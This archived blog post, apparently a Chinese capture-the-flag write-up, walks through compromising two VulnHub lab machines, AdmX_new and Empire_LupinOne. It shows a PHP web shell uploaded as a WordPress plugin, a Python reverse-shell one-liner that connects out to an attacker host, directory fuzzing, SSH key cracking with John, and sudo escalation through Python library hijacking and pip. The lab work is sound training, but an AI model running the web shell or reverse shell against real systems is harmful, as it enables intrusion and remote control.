---
title: Vuln AdmX_new & Empire_LupinOne
author: zsm
blog_name: Zsm's blog
blog_url: https://www.zhuangsanmeng.xyz/
source_url: https://www.zhuangsanmeng.xyz/posts/vuln_hmv2
published_at: '2024-12-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- zsm
- CTF
- Crypto
- 密码学
- Web安全
- 渗透测试
- writeup
- 开发笔记
- vuln
summary: Vuln AdmX_new & Empire_LupinOne wp
license: 版权归原作者所有
content_hash: sha256:cb3fd87fa07293a2f64b197363a585e3bda9ecdd2f44b1493f61a19c1133d043
---

> **原文标题**：Vuln AdmX_new & Empire_LupinOne
> **作者 / 博客**：zsm（[Zsm's blog](https://www.zhuangsanmeng.xyz/)）
> **原文链接**：<https://www.zhuangsanmeng.xyz/posts/vuln_hmv2>
> **发布日期**：2024-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Vuln AdmX_new & Empire_LupinOne

2024-12-12

[渗透](/archive/?category=%E6%B8%97%E9%80%8F)

/

 [vuln](/archive/?tag=vuln)

491 字

2 分钟

## AdmX_new

### 靶场链接

<https://download.vulnhub.com/admx/AdmX_new.7z>

### 日常扫描

![image.png](./images/01.webp)

只有80端口开放，直接访问没什么东西，dirb扫描出来wordpress，访问看看，发现很慢，burp抓包发现重定向到192.168.159.145

![image-1.png](./images/02.webp)

### getshell

wordpress的后台登陆在wp-login.php,爆破账号密码得到admin/adam14,进入后台第一时间想着图片马传上去，然后蚁剑连接，结果一直失败，后面发现可以传插件，打包成zip传上去

```
<?phpif(isset($_GET['cmd']))        {                system($_GET['cmd']);        }
?>
```

尝试访问<http://192.168.64.9/wordpress/wp-content/plugins/wordpress_getshell.php?cmd=id>

![image-2.png](./images/03.webp)

哎，可以执行，尝试python反弹shell

> python3 -c ‘import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((“192.168.64.3”,4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(“/bin/bash”)’

![image-3.png](./images/04.webp)

![image-4.png](./images/05.webp)

### 提权

成功之后sudo -l看看文件执行权限，发现

![image-5.png](./images/06.webp)

直接执行这个，

![image-6.png](./images/07.webp)

成功拿到root

## Empire_LupinOne

### 靶场链接

<https://www.vulnhub.com/entry/empire-lupinone,750/>

### 扫描

![image.png](./images/08.webp)

访问80端口看看

![image-1.png](./images/09.webp)

一个图片，源码里面也什么都没有
dirb直接扫目录啥都没有，robots.txt里面有一个

![image-2.png](./images/10.webp)

但是访问这个页面又是一个404,在旧版本的Apache服务器中，~ 指代用户主目录，可以用fuzz进行测试

> wfuzz -c -z file,/usr/share/wordlists/wfuzz/general/common.txt —hc 403,404 <http://192.168.64.15/~FUZZ>

扫描出来secret页面，

![image-3.png](./images/11.webp)

大概发现是有个账号，还缺一个密码，在这个下面继续探测

> wfuzz -c -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt —hc 404,403 -u <http://192.168.64.15/~secret/.FUZZ.txt>

发现.mysecret.txt，访问一下

![image-4.png](./images/12.webp)

### getshell

估计就是ssh的密钥，不过被简单的加密了，扔厨子里面，base58直接出来
返回kali，vim一个sshkey，扔进去，然后用join暴力破解

> /usr/share/john/ssh2john.py sshkey > hash
> john —wordlist=/usr/share/wordlists/fasttrack.txt hash

得到密码P@55w0rd!

![image-5.png](./images/13.webp)

### 提权

sudo -l看看

![image-6.png](./images/14.webp)

大概是自己写了个python库，然后这个python文件可以执行他，而且是另一个号的权限，那么就可以通过这个提权，

> find /usr/ -name ‘*webbrowser*’
> /usr/lib/python3.9/webbrowser.py

![image-7.png](./images/15.webp)

往里面写一个binsh试试（这个靶机怎么vim都没有啊啊）

![image-8.png](./images/16.webp)

执行之后确实提升权限了，但是还不是root，再来sudo -l一下，发现可以执行pip，直接pip提权

![image-9.png](./images/17.webp)

这个时候就结束了

Vuln AdmX_new & Empire_LupinOne

<https://www.zhuangsanmeng.xyz/posts/vuln_hmv2/>

作者

zsm

发布于

2024-12-12

许可协议

MIT

部分信息可能已经过时

[Vuln EvilBox:One & BoredHackerBlog_Cloud_AV](/posts/vuln_hmv1/) [wsl2 + arch + sagemath](/posts/wsl2archsagemath/)

[豫ICP备2024048128号-1](https://beian.miit.gov.cn/)

NORMAL | © 2026 zsm |     main

utf-8 | astro  | [RSS](/rss/) [Atom](/atom/) [Sitemap](/sitemap-index.xml)
